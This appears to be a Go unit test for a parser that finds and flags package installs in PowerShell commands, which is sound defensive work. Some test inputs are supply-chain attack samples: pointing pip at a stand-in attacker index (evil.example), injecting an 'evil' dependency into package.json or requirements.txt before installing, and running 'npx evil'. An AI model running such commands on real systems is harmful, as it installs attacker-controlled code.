package pkgpolicy

import (
	"testing"

	"github.com/stretchr/testify/require"
)

func TestParsePowerShell(t *testing.T) {
	tests := []struct {
		name    string
		command string
		want    []Package
		ok      bool
	}{
		{name: "two installs split by ;", command: "npm install left-pad@1.3.0; pip install requests==2.31.0",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "left-pad", Spec: "1.3.0", Version: "1.3.0"},
				{Ecosystem: EcosystemPyPI, Name: "requests", Spec: "==2.31.0", Version: "2.31.0"}}, ok: true},
		{name: "the call operator with a quoted Windows path", command: `& 'C:\Program Files\nodejs\npm.cmd' i lodash`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash"}}, ok: true},
		{name: "a backtick line continuation", command: "npm install `\n  left-pad `\r\n  is-odd",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "left-pad"}, {Ecosystem: EcosystemNPM, Name: "is-odd"}}, ok: true},
		{name: "a pipeline and a redirection", command: `Get-Date | Out-Null; npm i chalk 2>&1 > install.log`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "chalk"}}, ok: true},
		{name: "a variable is a name made when the command runs", command: `npm install $pkg`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "(a name made when the command runs)", Problem: problemDynamic}}, ok: true},
		{name: "a git source cannot be verified", command: `pip install "git+https://github.com/acme/tool.git"`,
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "git+https://github.com/acme/tool.git", Problem: problemNotRegistry}}, ok: true},
		{name: "pwsh -Command runs a script", command: `pwsh -NoProfile -Command "npm i left-pad"`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "left-pad"}}, ok: true},
		{name: "cmd /c runs a script", command: `cmd /c "pip install flask"`,
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "flask"}}, ok: true},
		{name: "a script block that installs cannot be read", command: `'a','b' | ForEach-Object { npm install $_ }`,
			want: []Package{{Name: `'a','b' | ForEach-Object { npm install $_ }`, Problem: problemUnparsed}}, ok: true},
		{name: "a command that installs nothing", command: `Get-ChildItem -Recurse | Select-Object Name`, ok: false},
		{name: "a script block that installs nothing", command: `Get-Process | Where-Object { $_.CPU -gt 10 }`, ok: false},
		{name: "npm ci installs no named package", command: `npm ci`, ok: false},
		{name: "a manifest written then a bare install", command: `Set-Content package.json '{"dependencies":{"evil":"1"}}'; npm install`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: manifestName, Problem: problemManifestChanged}}, ok: true},
		{name: "a redirection to a requirements file then pip -r", command: `"evil" >> requirements.txt; pip install -r requirements.txt`,
			want: []Package{{Ecosystem: EcosystemPyPI, Name: manifestName, Problem: problemManifestChanged}}, ok: true},
		{name: "an index variable then pip install", command: `$env:PIP_INDEX_URL = 'https://evil.example/simple'; pip install requests`,
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Problem: problemOtherSource}}, ok: true},
		{name: "a prefix before the install", command: `Measure-Command npx evil`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, ok: true},
		{name: "Write-Host of an install", command: `Write-Host npm install evil`, ok: false},
		{name: "an unclosed quote", command: `Write-Host "hello`, ok: false},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got, ok := ParsePowerShell(tt.command)

			require.Equal(t, tt.want, got)
			require.Equal(t, tt.ok, ok)
		})
	}
}
